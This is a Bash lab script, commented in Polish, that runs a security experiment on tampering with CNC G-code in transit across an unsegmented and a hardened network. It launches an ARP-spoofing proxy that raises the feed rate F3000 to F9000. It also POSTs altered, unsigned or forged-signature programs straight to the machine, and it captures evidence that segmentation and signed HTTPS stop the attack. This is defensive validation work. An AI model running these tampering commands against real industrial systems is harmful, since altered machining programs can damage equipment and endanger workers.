#!/usr/bin/env bash
# Eksperyment T16: kontrolowana podmiana G-code w locie (Tampering, ATT&CK T0830 + T0843).
# Trzy pozycje atakującego, wszystkie na kanale C01 (stacja CAD -> obrabiarka; w v0 jawny HTTP 8080,
# w v1 po KO11 HTTPS 8443 z podpisem wydania G-code):
#   A. v0, z przejętego komputera biurowego (biuro-pc) w płaskiej sieci — podmiana UDANA,
#   B. v1, z przejętego biura (Z6) — ten sam atak NIEUDANY (segmentacja odcina biuro od OT),
#   C. v1, z przejętego urządzenia wewnątrz strefy Z1 (atakujacy-z1) — podmiana NIEUDANA po KO11:
#      C01 idzie po HTTPS, a obrabiarka odrzuca program bez poprawnego podpisu wydania (`program_odrzucony`).
# Narzędzie: lab/obrazy/atakujacy/podmien_gcode.py (arpspoof + nftables redirect + proxy HTTP).
# Dowód podmiany: obrabiarka loguje `program_wczytany` z innym SHA-256 niż stacja CAD w `program_wyslany`.
# Po nieudanym przechwyceniu w pozycji C atakujący wysyła zmieniony program prosto na obrabiarkę (bez podpisu
# i z fałszywym podpisem): dowód KO11 to dwa wpisy `program_odrzucony` z jego adresem.
# Wynik w evidence/etap-4/po-korekcie/ (T34; nagrania, zrzuty tshark, konsola, logi labu, liczniki zapór).
# Migawka sprzed korekty w evidence/etap-4/ zostaje bez zmian; inny katalog: T16_WYJSCIE=<katalog>.
#
# Uruchomienie: make t16 (albo workflow `dowody`, cel t16). Oba laby muszą być wyłączone (make v0-down v1-down);
# skrypt je zatrzymuje.
set -euo pipefail
cd "$(dirname "$0")/.."

OBRAZ_ROUTER="${WT_REJESTR:-wood-tech}/router:${WT_TAG:-dev}"
OBRAZ_ATAKUJACY="${WT_REJESTR:-wood-tech}/atakujacy:${WT_TAG:-dev}"
OUT="${T16_WYJSCIE:-evidence/etap-4/po-korekcie}"
PODMIEN=/usr/local/bin/podmien_gcode.py
TSHARK=(docker run --rm --network none -v "$PWD/$OUT:/cap:ro" --entrypoint tshark "$OBRAZ_ATAKUJACY" -n)
KONSOLA=$OUT/konsola-t16.txt
LEGALNY=$(sha256sum lab/wspolne/projekty/blat-stolu.nc | cut -d' ' -f1)

mkdir -p "$OUT"
rm -f "$OUT"/v0-zaklad.pcap "$OUT"/v1-z1-komorka.pcap "$OUT"/v1-z6-biuro.pcap "$OUT"/zrzut-t16-*.txt "$KONSOLA" "$OUT"/logi-*.txt "$OUT/zapory-v1.txt"
echo "# Eksperyment T16: podmiana G-code w locie. Legalny SHA-256 blat-stolu.nc: $LEGALNY" >"$KONSOLA"

# Wynik etapu: na ekran i do konsoli atakującego (podsumowanie na końcu czyta ją po słowie WYNIK).
wynik() {
  echo "$1"
  echo "$1" >>"$KONSOLA"
}

# Nagrywarka na mostach hosta (bez sudo, tcpdump z obrazu routera).
nagraj() {
  docker run -d --rm --no-healthcheck --name "wt-t16-$2" --net host --cap-add NET_RAW --cap-add NET_ADMIN \
    -v "$PWD/$OUT:/cap" --entrypoint timeout "$OBRAZ_ROUTER" "$CZAS" \
    tcpdump -i "$1" -nn -U -w "/cap/$2.pcap" >/dev/null
}

# Wczytane przez obrabiarkę skróty programu blat-stolu.nc (po jednym rekordzie JSON na linię).
skroty_cnc1() {
  docker compose -f "$COMPOSE" --profile atak logs --no-log-prefix cnc-1 2>/dev/null |
    grep program_wczytany | grep blat-stolu.nc | grep -o '"sha256": "[0-9a-f]*"' | cut -d'"' -f4
}

# Pozycja C po KO11: zmieniony program (F3000 -> F9000) wysłany z atakujacy-z1 prosto na cnc-1 po HTTPS.
# Atakujący zna treść programu, ale nie ma klucza wydania. $1 = opis, dalej opcjonalny nagłówek dla curl.
wstrzyknij() {
  local opis=$1 kod
  shift
  kod=$(sed 's/F3000/F9000/' lab/wspolne/projekty/blat-stolu.nc |
    docker compose -f "$COMPOSE" --profile atak exec -T atakujacy-z1 curl -sk -o /dev/null -w '%{http_code}' -m 10 \
      -X POST -H 'X-Program: blat-stolu.nc' "$@" --data-binary @- https://10.10.11.11:8443/program) || true
  echo "[C] wstrzykniecie ($opis): POST https://10.10.11.11:8443/program -> HTTP ${kod:-brak}" | tee -a "$KONSOLA"
}

# Czeka (do 100 s) aż cnc-1 odbierze legalny program — punkt odniesienia przed atakiem.
czekaj_na_legalny() {
  for _ in $(seq 1 50); do
    if skroty_cnc1 | grep -q "$LEGALNY"; then return 0; fi
    sleep 2
  done
  echo "UWAGA: cnc-1 nie odebrała legalnego programu (routing?)" >>"$KONSOLA"
}

# Czeka (do 90 s) aż cnc-1 wykona program o SHA innym niż legalny (dowód podmiany). Zwraca 0/1.
czekaj_na_podmiane() {
  for _ in $(seq 1 45); do
    if skroty_cnc1 | grep -qv "$LEGALNY" && [ "$(skroty_cnc1 | grep -cv "$LEGALNY")" -gt 0 ]; then return 0; fi
    sleep 2
  done
  return 1
}

# ---------------------------------------------------------------------------------------------------
# Pozycja A: v0, podmiana z przejętego biura w płaskiej sieci.
# ---------------------------------------------------------------------------------------------------
COMPOSE=lab/v0/compose.yaml
CZAS=130
make obrazy
docker compose -f "$COMPOSE" --profile atak up -d --wait --wait-timeout 120
echo "[A] v0: czekam na pierwszy legalny program"
czekaj_na_legalny
nagraj wt0-zaklad v0-zaklad
sleep 2
echo "[A] v0: podmiana w locie z biura (cad 10.10.0.41 <-> cnc-1 10.10.0.11, F3000 -> F9000)"
docker compose -f "$COMPOSE" --profile atak exec -T -d biuro-pc \
  python3 "$PODMIEN" --ofiara-a 10.10.0.41 --ofiara-b 10.10.0.11 --szukaj F3000 --wstaw F9000 --czas 90
if czekaj_na_podmiane; then wynik "[A] WYNIK: podmiana z biura UDANA (v0)"; else wynik "[A] WYNIK: brak podmiany (v0)"; fi
docker wait wt-t16-v0-zaklad >/dev/null 2>&1 || true
docker compose -f "$COMPOSE" --profile atak logs --no-color --timestamps cad-stacja cnc-1 2>/dev/null |
  grep -E 'program_wyslany|program_wczytany|przeciazenie_wrzeciona' | sort -t '|' -k2,2 >"$OUT/logi-v0.txt"
{
  echo "# Pozycja A (v0): stacja CAD wysłała legalny SHA, obrabiarka wykonała inny (podmiana w locie)."
  echo "# Legalny SHA-256 blat-stolu.nc: $LEGALNY"
  echo "# Wykonane przez cnc-1 (program_wczytany):"
  skroty_cnc1 | sort -u | sed 's/^/#   /'
  echo
  strumien=$("${TSHARK[@]}" -r /cap/v0-zaklad.pcap -Y 'http.request.method == "POST" && ip.dst == 10.10.0.11' \
    -T fields -e tcp.stream 2>/dev/null | sed -n 1p)
  if [ -n "$strumien" ]; then
    "${TSHARK[@]}" -r /cap/v0-zaklad.pcap -q -z "follow,tcp,ascii,$strumien" 2>/dev/null
  else
    echo "brak żądania POST /program w nagraniu"
  fi
} >"$OUT/zrzut-t16-1-podmiana-v0.txt"
docker compose -f "$COMPOSE" --profile atak down

# ---------------------------------------------------------------------------------------------------
# Pozycje B i C: v1, ten sam atak z biura (nieudany) i z wnętrza strefy Z1 (nieudany po KO11).
# ---------------------------------------------------------------------------------------------------
COMPOSE=lab/v1/compose.yaml
CZAS=170
make v1-certs v1-passwd v1-podpisy
docker compose -f "$COMPOSE" --profile atak up -d --wait --wait-timeout 120
echo "[B/C] v1: czekam na pierwszy legalny program przez zaporę OT"
czekaj_na_legalny
nagraj wt1-z1 v1-z1-komorka
nagraj wt1-z6 v1-z6-biuro
sleep 2

echo "[B] v1: ten sam atak z biura (Z6), oczekiwane niepowodzenie"
docker compose -f "$COMPOSE" --profile atak exec -T -d biuro-pc \
  python3 "$PODMIEN" --ofiara-a 10.10.30.41 --ofiara-b 10.10.11.11 --szukaj F3000 --wstaw F9000 --port 8443 --czas 45
sleep 48
if skroty_cnc1 | grep -qv "$LEGALNY" && [ "$(skroty_cnc1 | grep -cv "$LEGALNY")" -gt 0 ]; then
  wynik "[B] WYNIK: z biura podmiana UDANA (nieoczekiwane!)"
else
  wynik "[B] WYNIK: z biura podmiana NIEUDANA (segmentacja) - zgodnie z oczekiwaniem"
fi

echo "[C] v1: podmiana z wnętrza strefy Z1 (fw-ot 10.10.11.254 <-> cnc-1 10.10.11.11)"
docker compose -f "$COMPOSE" --profile atak exec -T -d atakujacy-z1 \
  python3 "$PODMIEN" --ofiara-a 10.10.11.254 --ofiara-b 10.10.11.11 --szukaj F3000 --wstaw F9000 --port 8443 --czas 90
if czekaj_na_podmiane; then
  wynik "[C] WYNIK: z wnetrza Z1 podmiana UDANA"
else
  wynik "[C] WYNIK: z wnetrza Z1 podmiana NIEUDANA (KO11: HTTPS i podpis wydania)"
fi
echo "[C] v1: zmieniony program prosto na cnc-1 (bez podpisu i z fałszywym podpisem)"
wstrzyknij "bez podpisu"
wstrzyknij "falszywy podpis" -H "X-Podpis: $(head -c 64 /dev/zero | base64 -w0)"
sleep 2

docker wait wt-t16-v1-z1-komorka wt-t16-v1-z6-biuro >/dev/null 2>&1 || true
docker compose -f "$COMPOSE" --profile atak logs --no-color --timestamps cad-stacja cnc-1 2>/dev/null |
  grep -E 'program_wyslany|program_wczytany|program_odrzucony|blad_polaczenia|blad_wysylki|przeciazenie_wrzeciona' | sort -t '|' -k2,2 >"$OUT/logi-v1.txt"
{
  for zapora in fw-it fw-ot; do
    echo "# $zapora: nft list chain inet filter forward"
    docker compose -f "$COMPOSE" --profile atak exec -T "$zapora" nft list chain inet filter forward
    echo
  done
} >"$OUT/zapory-v1.txt"

{
  echo "# Pozycja B (v1, biuro Z6): ten sam atak co w v0 nie przechwytuje kanału C01 — z biura nie ma drogi do OT."
  echo "# Ramki z biura (10.10.40.66) w strefie komórki Z1: $("${TSHARK[@]}" -r /cap/v1-z6-biuro.pcap \
    -Y 'ip.addr == 10.10.11.11' -T fields -e frame.number 2>/dev/null | wc -l)"
  echo "# SYN z biura do obrabiarki na :8443 bez odpowiedzi (same próby): "
  "${TSHARK[@]}" -r /cap/v1-z6-biuro.pcap -Y 'tcp.dstport == 8443 && tcp.flags.syn == 1' 2>/dev/null | sed -n '1,10p'
} >"$OUT/zrzut-t16-2-biuro-v1.txt"
{
  echo "# Pozycja C (v1, wnętrze Z1): po KO11 atakujący w strefie komórki nie podmienia G-code — C01 idzie po HTTPS z podpisem wydania."
  echo "# Legalny SHA-256 blat-stolu.nc: $LEGALNY"
  echo "# Wykonane przez cnc-1 (program_wczytany):"
  skroty_cnc1 | sort -u | sed 's/^/#   /'
  echo
  strumien=$("${TSHARK[@]}" -r /cap/v1-z1-komorka.pcap -Y 'http.request.method == "POST" && ip.dst == 10.10.11.11' \
    -T fields -e tcp.stream 2>/dev/null | sed -n '$p')
  if [ -n "$strumien" ]; then
    "${TSHARK[@]}" -r /cap/v1-z1-komorka.pcap -q -z "follow,tcp,ascii,$strumien" 2>/dev/null
  else
    echo "brak żądania POST /program w nagraniu (G-code idzie po HTTPS, w strefie Z1 widać tylko rekordy TLS na 8443)"
    "${TSHARK[@]}" -r /cap/v1-z1-komorka.pcap -Y 'tcp.port == 8443 && tls' 2>/dev/null | sed -n '1,20p'
  fi
} >"$OUT/zrzut-t16-3-wnetrze-v1.txt"
docker compose -f "$COMPOSE" --profile atak down

echo
echo "=== Podsumowanie (konsola-t16.txt) ==="
grep WYNIK "$KONSOLA" 2>/dev/null || grep -h "WYNIK" "$OUT"/*.txt 2>/dev/null || true
find "$OUT" -mindepth 1 -maxdepth 1 ! -name 't17-*' ! -name README.md -exec ls -ld {} +
